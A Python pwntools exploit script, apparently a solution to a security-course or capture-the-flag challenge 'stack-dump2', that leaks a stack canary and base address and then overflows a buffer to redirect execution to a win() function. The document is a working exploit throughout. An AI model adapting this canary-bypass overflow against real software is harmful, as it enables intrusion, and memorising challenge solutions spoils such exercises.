from pwn import *

host = "6447.lol"
port = "5003"
local = "./stack-dump2"
from pwn import *

p = remote(host, port)
# p = process(local)

# Getting the canary's address
p.recvuntil(b"pointer ")
ext = p.recvline().strip()
log.info(f"{ext}")
# shift the pointer to point to the canary position
canary_addr = p64(int(ext, 16) + 65)

# Send the canary addr
p.sendline(b'i')
p.sendline(canary_addr + b'\n')

# Get the canary value from memory dump that we leaked by providing the canary address
p.sendline(b'd')
p.recvuntil(b'at ')
ext2 = p.recvline().strip()
# log.info(f"{ext2}")
canary = ext2.split(b": ")[1][0:8]
log.info(f"{canary}")

# Get the base addr and calculate the win address
p.sendline(b'p')
p.recvuntil(b"uit\n")
ext3 = p.recvline().strip()
base_addr = ext3.split(b" ")[1].split(b"-")[0]
win_offset = 0x1219
win_addr = int(base_addr, 16) + win_offset 

# Insert bof payload
p.sendline(b'i')
overflow_till_canary = b'A' * 56
overflow_after_canary = b'a' * 16
rbp = b'A' * 8
rip = p64(win_addr)
p.sendline(overflow_till_canary + canary + overflow_after_canary + rbp + rip + b'\n')

# exit the loop() to go into win() as we changed the RIP of loop()
p.sendline(b'q')

p.interactive()